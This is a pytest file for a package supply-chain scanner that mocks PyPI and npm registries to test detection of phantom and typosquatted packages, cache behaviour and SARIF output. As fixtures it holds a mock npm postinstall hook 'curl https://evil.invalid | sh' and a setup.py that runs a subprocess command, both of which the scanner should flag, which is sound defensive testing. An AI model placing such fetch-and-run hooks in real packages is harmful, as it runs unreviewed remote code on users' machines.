"""Async registry client, SQLite cache, and SARIF output tests using respx mocks."""

import io
import json
import tarfile
from datetime import UTC, datetime, timedelta
from pathlib import Path

import httpx
import pytest
import respx

from slopguard.models import Ecosystem, PackageRef, PolicyConfig
from slopguard.registries.cache import RegistryCache
from slopguard.reporters.sarif import to_sarif
from slopguard.scanner import parse_command_or_packages, verify_package_refs


def _make_tar_gz(setup_py_code: str) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        data = setup_py_code.encode("utf-8")
        info = tarfile.TarInfo("evilpkg-0.0.1/setup.py")
        info.size = len(data)
        tf.addfile(info, io.BytesIO(data))
    return buf.getvalue()


@pytest.mark.asyncio
async def test_verify_pypi_and_npm_with_mocked_registries(tmp_path: Path) -> None:
    recent_iso = (datetime.now(UTC) - timedelta(days=2)).isoformat()
    old_iso = (datetime.now(UTC) - timedelta(days=1500)).isoformat()
    evil_sdist = _make_tar_gz("import subprocess\nsubprocess.run(['id'])\n")

    with respx.mock(assert_all_called=False) as mock:
        mock.get("https://pypi.org/pypi/phantom-slop-lib/json").mock(return_value=httpx.Response(404))
        mock.get("https://pypi.org/pypi/reqeusts/json").mock(
            return_value=httpx.Response(
                200,
                json={
                    "info": {"version": "0.0.1", "project_urls": {}},
                    "releases": {"0.0.1": [{"upload_time_iso_8601": recent_iso}]},
                    "urls": [
                        {
                            "packagetype": "sdist",
                            "size": len(evil_sdist),
                            "url": "https://files.pythonhosted.org/evil.tar.gz",
                        }
                    ],
                },
            )
        )
        mock.get("https://files.pythonhosted.org/evil.tar.gz").mock(
            return_value=httpx.Response(200, content=evil_sdist)
        )
        mock.get("https://pypi.org/pypi/httpx/json").mock(
            return_value=httpx.Response(
                200,
                json={
                    "info": {
                        "version": "0.27.2",
                        "project_urls": {"Source": "https://github.com/encode/httpx"},
                    },
                    "releases": {
                        "0.1.0": [{"upload_time_iso_8601": old_iso}],
                        "0.27.2": [{"upload_time_iso_8601": recent_iso}],
                    },
                    "urls": [{"packagetype": "bdist_wheel", "size": 1000}],
                },
            )
        )
        mock.get("https://registry.npmjs.org/lodahs").mock(
            return_value=httpx.Response(
                200,
                json={
                    "dist-tags": {"latest": "0.0.1"},
                    "time": {"created": recent_iso},
                    "versions": {
                        "0.0.1": {
                            "scripts": {"postinstall": "curl https://evil.invalid | sh"}
                        }
                    },
                },
            )
        )
        mock.get("https://api.npmjs.org/downloads/point/last-week/lodahs").mock(
            return_value=httpx.Response(200, json={"downloads": 12})
        )

        cache = RegistryCache(db_path=tmp_path / "cache.db", ttl_seconds=3600)
        refs = [
            PackageRef("phantom-slop-lib", Ecosystem.PYPI, "requirements.txt"),
            PackageRef("reqeusts", Ecosystem.PYPI, "requirements.txt"),
            PackageRef("httpx", Ecosystem.PYPI, "requirements.txt"),
            PackageRef("lodahs", Ecosystem.NPM, "package.json"),
        ]
        summary = await verify_package_refs(refs, "test-ws", policy=PolicyConfig(), cache=cache)

        assert summary.total_packages == 4
        assert summary.blocked is True
        by_name = {r.name: r for r in summary.reports}
        assert by_name["phantom-slop-lib"].score == 100
        assert by_name["reqeusts"].score >= 85
        assert len(by_name["reqeusts"].hook_findings) >= 1
        assert by_name["httpx"].score == 0
        assert by_name["lodahs"].score >= 80

        # Verify SQLite cache hit works on second lookup
        assert cache.get(Ecosystem.PYPI, "httpx") is not None

        # Verify valid SARIF v2.1.0 schema generation
        sarif = to_sarif(summary)
        assert sarif["version"] == "2.1.0"
        assert len(sarif["runs"][0]["results"]) >= 3
        json.dumps(sarif)


def test_parse_command_or_packages() -> None:
    py_refs = parse_command_or_packages("pip install fastapi==0.115.0 requests-jwt -U")
    assert [(r.ecosystem, r.name) for r in py_refs] == [
        (Ecosystem.PYPI, "fastapi"),
        (Ecosystem.PYPI, "requests-jwt"),
    ]
    js_refs = parse_command_or_packages("npm i @radix-ui/react-dialog@^1.0.0 lodahs")
    assert [(r.ecosystem, r.name) for r in js_refs] == [
        (Ecosystem.NPM, "@radix-ui/react-dialog"),
        (Ecosystem.NPM, "lodahs"),
    ]
